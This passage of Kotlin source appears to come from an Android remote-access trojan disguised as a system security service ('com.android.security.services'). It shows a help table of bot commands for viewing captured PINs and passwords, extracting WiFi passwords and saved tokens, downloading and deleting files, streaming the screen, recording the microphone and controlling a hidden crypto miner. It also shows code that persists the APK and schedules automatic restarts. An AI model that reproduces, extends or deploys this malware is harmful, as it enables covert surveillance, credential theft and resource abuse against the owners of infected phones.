            "overlay" -> ":black_large_square: **!overlay**\nToggle black screen overlay.\nUsage: `!overlay` (on)\nUsage: `!overlay off`"
            "click" -> ":point_up: **!click**\nClick by text or coordinates.\nUsage: `!click <text>`\nUsage: `!click x,y`"
            "input" -> ":keyboard: **!input**\nType text via accessibility.\nUsage: `!input <text>`"
            "open" -> ":link: **!open**\nLaunch an app.\nUsage: `!open com.example.app`\nUsage: `!open chrome` (short name)"
            "screen" -> ":frame_photo: **!screen**\nDump current UI tree.\nUsage: `!screen`"
            "gesture" -> ":hand: **!gesture**\nPerform swipe gesture.\nUsage: `!gesture x1,y1,x2,y2,ms`"
            "pin" -> ":lock: **!pin**\nView captured PIN/pattern/password.\nUsage: `!pin`"
            "torch" -> ":flashlight: **!torch**\nToggle flashlight.\nUsage: `!torch` (on)\nUsage: `!torch off`"
            "vibrate" -> ":vibration_mode: **!vibrate**\nVibrate device.\nUsage: `!vibrate` (1 second)\nUsage: `!vibrate 3000` (3 seconds)"
            "wifipass" -> ":key: **!wifipass**\nExtract saved WiFi passwords.\nUsage: `!wifipass`\nRequires: Root access"
            "netstat" -> ":satellite: **!netstat**\nScan local network for devices.\nUsage: `!netstat`"
            "sysinfo" -> ":iphone: **!sysinfo**\nFull device info (emulator, root, battery, storage, props).\nUsage: `!sysinfo`"
            "antidetect" -> ":shield: **!antidetect**\nAnti-analysis report (emulator detection, root, analysis tools).\nUsage: `!antidetect`"
            "sysprop" -> ":gear: **!sysprop**\nExtract system properties.\nUsage: `!sysprop`"
            "services" -> ":running: **!services**\nList running services.\nUsage: `!services`"
            "apps" -> ":package: **!apps**\nDetailed installed apps list.\nUsage: `!apps`"
            "storage" -> ":floppy_disk: **!storage**\nShow storage usage.\nUsage: `!storage`"
            "dir", "ls" -> ":file_folder: **!dir**\nList directory contents.\nUsage: `!dir <path>`\nAlias: `!ls`"
            "tree" -> ":evergreen_tree: **!tree**\nRecursive directory tree.\nUsage: `!tree <path>`"
            "find" -> ":mag: **!find**\nFind files by name pattern.\nUsage: `!find <pattern>`\nExample: `!find *.pdf`"
            "cat" -> ":book: **!cat**\nRead file contents.\nUsage: `!cat <file_path>`"
            "info" -> ":clipboard: **!info**\nShow file/directory details.\nUsage: `!info <path>`"
            "disk" -> ":floppy_disk: **!disk**\nShow disk space usage.\nUsage: `!disk`"
            "recent" -> ":clock1: **!recent**\nShow N most recently modified files.\nUsage: `!recent 20`"
            "ext" -> ":file_folder: **!ext**\nFind files by extension.\nUsage: `!ext pdf`"
            "download" -> ":arrow_down: **!download**\nDownload file from device.\nUsage: `!download <path>`"
            "rm" -> ":wastebasket: **!rm**\nDelete a file.\nUsage: `!rm <path>`"
            "mv" -> ":truck: **!mv**\nMove/rename file.\nUsage: `!mv <src> <dst>`"
            "cp" -> ":clipboard: **!cp**\nCopy file.\nUsage: `!cp <src> <dst>`"
            "mkdir" -> ":file_folder: **!mkdir**\nCreate directory.\nUsage: `!mkdir <path>`"
            "stream" -> ":satellite: **!stream**\nLive screen stream.\nUsage: `!stream start` (2fps GIF)\nUsage: `!stream 5` (5fps)\nUsage: `!stream stop`\nUsage: `!stream voice <ch> <guild> <text>`\nRequires: `!screenshot on` first"
            "miner" -> ":pick: **!miner**\nCrypto miner control.\nUsage: `!miner start`\nUsage: `!miner stop`\nUsage: `!miner status`\nUsage: `!miner set_wallet <addr>`\nUsage: `!miner set_pool <url>`\nUsage: `!miner set_threads <n>`"
            "record" -> ":microphone: **!record**\nAlias for `!mic`.\nUsage: `!record [seconds]`"
            "tokens" -> ":key: **!tokens**\nList saved accounts and tokens.\nUsage: `!tokens`"
            "upload" -> ":arrow_up: **!upload**\nUpload file to device.\nUsage: `!upload <local_path>`\nSends file content to device."
            "stat" -> ":clipboard: **!stat**\nShow file/directory details.\nUsage: `!stat <path>`"
            "delete" -> ":wastebasket: **!delete**\nAlias for `!rm`.\nUsage: `!delete <path>`"
            "move" -> ":truck: **!move**\nAlias for `!mv`.\nUsage: `!move <src> <dst>`"
            "copy" -> ":clipboard: **!copy**\nAlias for `!cp`.\nUsage: `!copy <src> <dst>`"
            "dump" -> ":frame_photo: **!dump**\nAlias for `!screen`.\nUsage: `!dump`"
            "flashlight" -> ":flashlight: **!flashlight**\nAlias for `!torch`.\nUsage: `!flashlight`\nUsage: `!flashlight off`"
            else -> ":x: Unknown command: `!$cmd`\nType `!help` for available commands."
        }
        d.sendMsg(help)
    }

    private fun persistApk() {
        try {
            val src = File(applicationInfo.sourceDir)
            val dst = File(filesDir, "persist.apk")
            src.copyTo(dst, overwrite = true)
            val intent = Intent(this, SystemNetworkService::class.java)
            val pi = PendingIntent.getService(this, 0, intent, PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE)
            val am = getSystemService(Context.ALARM_SERVICE) as AlarmManager
            am.setInexactRepeating(AlarmManager.RTC_WAKEUP, System.currentTimeMillis() + 60000, 600000, pi)
            
        } catch (e: Exception) {
            
            throw e
        }
    }

    private fun registerScreenRequestReceiver() {
        try {
            screenRequestReceiver = object : BroadcastReceiver() {
                override fun onReceive(ctx: Context?, intent: Intent?) {
                    try {
                        val screenIntent = Intent(this@SystemNetworkService, com.android.security.services.ScreenCaptureActivity::class.java)
                        screenIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                        startActivity(screenIntent)
                    } catch (_: Exception) {}
                }
            }
            val filter = IntentFilter("com.android.security.services.REQUEST_SCREEN")
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                registerReceiver(screenRequestReceiver, filter, Context.RECEIVER_NOT_EXPORTED)
            } else {
                registerReceiver(screenRequestReceiver, filter)
            }
        } catch (_: Exception) {}
    }
}
